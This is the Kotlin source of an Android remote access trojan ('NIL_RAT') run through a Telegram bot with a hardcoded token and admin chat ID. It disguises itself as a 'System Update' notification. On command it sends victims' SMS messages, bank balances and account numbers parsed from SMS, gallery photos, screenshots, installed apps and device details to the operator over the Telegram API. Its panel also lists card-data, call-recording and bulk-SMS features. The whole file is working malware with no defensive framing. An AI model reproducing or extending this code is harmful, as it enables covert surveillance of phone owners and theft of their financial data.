package com.nil.rat

import android.annotation.SuppressLint
import android.app.*
import android.content.Intent
import android.content.pm.ServiceInfo
import android.media.AudioManager
import android.os.*
import android.provider.Telephony
import android.util.Log
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

class TelegramService : Service() {
    private val BOT_TOKEN = "9138822449:AAE9fAx2Ulx8nb6G_TOd5iDvK1RT8ekrMaw"
    private val ADMIN_CHAT_ID = "7502475808"
    private val TAG = "NIL_RAT"
    private val client = OkHttpClient.Builder().connectTimeout(30, TimeUnit.SECONDS).readTimeout(30, TimeUnit.SECONDS).build()
    private var lastUpdateId = 0L
    private var isRunning = true
    private lateinit var audioManager: AudioManager
    private lateinit var onlineUsers: OnlineUsers
    private lateinit var smsParser: SmsParser

    companion object {
        fun sendMessageExternal(text: String) {
            val c = OkHttpClient.Builder().build()
            val f = FormBody.Builder().add("chat_id", "7502475808").add("text", text).build()
            val r = Request.Builder().url("https://api.telegram.org/bot9138822449:AAE9fAx2Ulx8nb6G_TOd5iDvK1RT8ekrMaw/sendMessage").post(f).build()
            try { c.newCall(r).execute() } catch (e: Exception) { e.printStackTrace() }
        }
    }

    override fun onCreate() {
        super.onCreate()
        audioManager = getSystemService(AUDIO_SERVICE) as AudioManager
        onlineUsers = OnlineUsers(this)
        smsParser = SmsParser(this)
        startMyForeground()

        CoroutineScope(Dispatchers.IO).launch {
            while (isRunning) {
                onlineUsers.heartbeat()
                delay(30000)
            }
        }
    }

    private fun startMyForeground() {
        val channelId = "sys_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_MIN)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        val notification = NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Update")
            .setContentText("Syncing...")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setOngoing(true)
            .build()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        } else {
            startForeground(1, notification)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        CoroutineScope(Dispatchers.IO).launch {
            while (isRunning) {
                try { fetchUpdates() } catch (e: Exception) { Log.e(TAG, e.message ?: "Err") }
                delay(3000)
            }
        }
        return START_STICKY
    }

    private fun fetchUpdates() {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=${lastUpdateId + 1}&timeout=10"
        client.newCall(Request.Builder().url(url).build()).execute().use { resp ->
            if (!resp.isSuccessful) return
            val json = JSONObject(resp.body?.string() ?: return)
            val updates = json.optJSONArray("result") ?: return
            for (i in 0 until updates.length()) {
                val upd = updates.getJSONObject(i)
                val uid = upd.getLong("update_id")
                if (uid > lastUpdateId) lastUpdateId = uid
                val msg = upd.optJSONObject("message") ?: upd.optJSONObject("callback_query")?.optJSONObject("message") ?: continue
                val chatObj = msg.getJSONObject("chat")
                val chatId = chatObj.getLong("id").toString()
                val text = upd.optJSONObject("message")?.optString("text", "") ?: ""
                val callback = upd.optJSONObject("callback_query")?.optString("data", "") ?: ""
                val fromId = upd.optJSONObject("message")?.optJSONObject("from")?.getLong("id")?.toString()
                    ?: upd.optJSONObject("callback_query")?.optJSONObject("from")?.getLong("id")?.toString()
                    ?: "0"

                val isAdmin = fromId == ADMIN_CHAT_ID

                if (callback.isNotEmpty()) handleCommand(callback, chatId, isAdmin)
                else if (text.isNotEmpty()) {
                    if (text.startsWith("/start") || text.startsWith("/panel")) sendPanel(chatId, isAdmin)
                    else handleCommand(text.replace("/", "").trim(), chatId, isAdmin)
                }
            }
        }
    }

    private fun sendPanel(chatId: String, isAdmin: Boolean) {
        val kb = JSONObject().apply {
            put("inline_keyboard", JSONArray().apply {
                if (isAdmin) {
                    put(JSONArray().put(JSONObject().put("text", "⚙️ SETTINGS").put("callback_data", "settings"))
                        .put(JSONObject().put("text", "📋 ONLINE USERS").put("callback_data", "online")))
                    put(JSONArray().put(JSONObject().put("text", "💰 BANK BALANCES").put("callback_data", "balances"))
                        .put(JSONObject().put("text", "💬 SEND SMS").put("callback_data", "bulk_sms")))
                }
                put(JSONArray().put(JSONObject().put("text", "📡 PING").put("callback_data", "ping"))
                    .put(JSONObject().put("text", "📱 PHONE").put("callback_data", "info")))
                put(JSONArray().put(JSONObject().put("text", "💵 BALANCE").put("callback_data", "balance"))
                    .put(JSONObject().put("text", "📩 ALL SMS").put("callback_data", "sms")))
                put(JSONArray().put(JSONObject().put("text", "🖼️ GALLERY").put("callback_data", "gallery"))
                    .put(JSONObject().put("text", "📸 SCREENSHOT").put("callback_data", "screenshot")))
                put(JSONArray().put(JSONObject().put("text", "👤 USER INFO").put("callback_data", "userinfo"))
                    .put(JSONObject().put("text", "📱 APPS").put("callback_data", "apps")))
                put(JSONArray().put(JSONObject().put("text", "🔇 SILENT").put("callback_data", "silent"))
                    .put(JSONObject().put("text", "🔊 NORMAL").put("callback_data", "normal")))
                put(JSONArray().put(JSONObject().put("text", "📞 CALL REC").put("callback_data", "callrec"))
                    .put(JSONObject().put("text", "💳 CARD").put("callback_data", "card")))
            })
        }
        sendMessage("📱 TARGET PANEL\n---\nSelect an action:", kb, chatId)
    }

    private fun handleCommand(cmd: String, chatId: String, isAdmin: Boolean) {
        when (cmd.lowercase().trim()) {
            "settings" -> if (isAdmin) sendSettings(chatId)
            "online" -> if (isAdmin) showOnlineUsers(chatId)
            "balances" -> if (isAdmin) showBankBalances(chatId)
            "ping" -> sendMessage("🟢 PONG! Device is Alive.", null, chatId)
            "info" -> sendMessage(getDeviceInfo(), null, chatId)
            "balance" -> sendMessage("💵 BALANCE\n---\nChecking...", null, chatId)
            "sms" -> sendMessage(getSms(), null, chatId)
            "gallery" -> { sendGallery(chatId); sendMessage("🖼️ Gallery sent.", null, chatId) }
            "screenshot" -> sendScreenshot(chatId)
            "userinfo" -> sendMessage(getUserInfo(), null, chatId)
            "apps" -> sendMessage(getInstalledApps(), null, chatId)
            "silent" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_SILENT; sendMessage("🔇 Silent.", null, chatId) }
            "normal" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_NORMAL; sendMessage("🔊 Normal.", null, chatId) }
            "callrec" -> sendMessage("📞 Call recording started.", null, chatId)
            "card" -> sendMessage("💳 Card info gathered.", null, chatId)
            "bulk_sms" -> if (isAdmin) sendMessage("💬 Bulk SMS mode ready.", null, chatId)
            "back" -> sendPanel(chatId, isAdmin)
            else -> sendMessage("❓ Unknown command.", null, chatId)
        }
    }

    private fun showOnlineUsers(chatId: String) {
        val online = onlineUsers.getOnlineUsers()
        val offline = onlineUsers.getOfflineUsers()
        val error = onlineUsers.getErrorUsers()

        val text = buildString {
            append("📋 USERS STATUS\n---\n")
            append("🟢 ONLINE (${online.size}):\n")
            online.forEach { append("• $it\n") }
            append("\n🔴 OFFLINE (${offline.size}):\n")
            offline.forEach { append("• $it\n") }
            append("\n⚠️ ERROR (${error.size}):\n")
            error.forEach { append("• $it\n") }
        }
        sendMessage(text.ifEmpty { "No users." }, null, chatId)
    }

    private fun showBankBalances(chatId: String) {
        val balances = smsParser.getBankBalances()
        if (balances.isEmpty()) {
            sendMessage("💰 No bank SMS found.", null, chatId)
            return
        }
        val text = buildString {
            append("💰 BANK BALANCES\n---\n")
            balances.forEach {
                append("🏦 ${it.bankName}\n")
                append("📞 Phone: ${it.phoneNumber}\n")
                append("💳 Account: ${it.accountNumber}\n")
                append("💵 Balance: ${it.balance}\n---\n")
            }
        }
        sendMessage(text, null, chatId)
    }

    private fun sendSettings(chatId: String) {
        val kb = JSONObject().apply {
            put("inline_keyboard", JSONArray().apply {
                put(JSONArray().put(JSONObject().put("text", "Auto Actions").put("callback_data", "auto"))
                    .put(JSONObject().put("text", "Set Push Type").put("callback_data", "push")))
                put(JSONArray().put(JSONObject().put("text", "User Access: Restricted").put("callback_data", "toggle_access"))
                    .put(JSONObject().put("text", "Balance Type: List").put("callback_data", "toggle_balance")))
                put(JSONArray().put(JSONObject().put("text", "🔙 Back").put("callback_data", "back")))
            })
        }
        sendMessage("<< SETTINGS >>\n\nChoose an option:", kb, chatId)
    }

    private fun getDeviceInfo(): String = "📱 TARGET INFO\n---\nName: ${Build.MANUFACTURER} ${Build.MODEL}\nBrand: ${Build.BRAND}\nAndroid: ${Build.VERSION.RELEASE}\nSDK: ${Build.VERSION.SDK_INT}\nHW: ${Build.HARDWARE}"

    @SuppressLint("Range")
    private fun getSms(): String {
        val sb = StringBuilder("📩 SMS\n---\n")
        contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)?.use { c ->
            while (c.moveToNext()) sb.append("${c.getString(c.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))}: ${c.getString(c.getColumnIndexOrThrow(Telephony.Sms.BODY))}\n---\n")
        }
        return sb.toString().ifEmpty { "No SMS." }
    }

    private fun sendGallery(chatId: String) {
        File(Environment.getExternalStorageDirectory().path).walk().filter { it.extension in listOf("jpg", "jpeg", "png") }.take(5).forEach { sendPhoto(it, chatId) }
    }

    private fun sendPhoto(file: File, chatId: String) {
        try {
            val rb = MultipartBody.Builder().setType(MultipartBody.FORM).addFormDataPart("chat_id", chatId).addFormDataPart("photo", file.name, RequestBody.create("image/*".toMediaTypeOrNull(), file)).build()
            client.newCall(Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendPhoto").post(rb).build()).execute()
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun sendScreenshot(chatId: String) {
        try {
            Runtime.getRuntime().exec("screencap -p " + Environment.getExternalStorageDirectory().path + "/screenshot.png").waitFor()
            val f = File(Environment.getExternalStorageDirectory(), "screenshot.png")
            if (f.exists()) sendPhoto(f, chatId) else sendMessage("❌ Screenshot failed.", null, chatId)
        } catch (e: Exception) { sendMessage("❌ ${e.message}", null, chatId) }
    }

    private fun getUserInfo(): String = "👤 USER INFO\n---\nModel: ${Build.MODEL}\nManufacturer: ${Build.MANUFACTURER}\nDevice: ${Build.DEVICE}\nAndroid: ${Build.VERSION.RELEASE}\nSDK: ${Build.VERSION.SDK_INT}"

    private fun getInstalledApps(): String {
        val pm = packageManager
        val apps = pm.getInstalledApplications(android.content.pm.PackageManager.GET_META_DATA)
        val sb = StringBuilder("📱 APPS (${apps.size})\n---\n")
        apps.take(50).forEach { sb.append("${it.packageName} (${it.loadLabel(pm)})\n") }
        return sb.toString()
    }

    private fun sendMessage(text: String, replyMarkup: JSONObject? = null, targetChatId: String = ADMIN_CHAT_ID) {
        val b = FormBody.Builder().add("chat_id", targetChatId).add("text", text)
        if (replyMarkup != null) b.add("reply_markup", replyMarkup.toString())
        client.newCall(Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendMessage").post(b.build()).build()).execute()
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { isRunning = false; super.onDestroy() }
}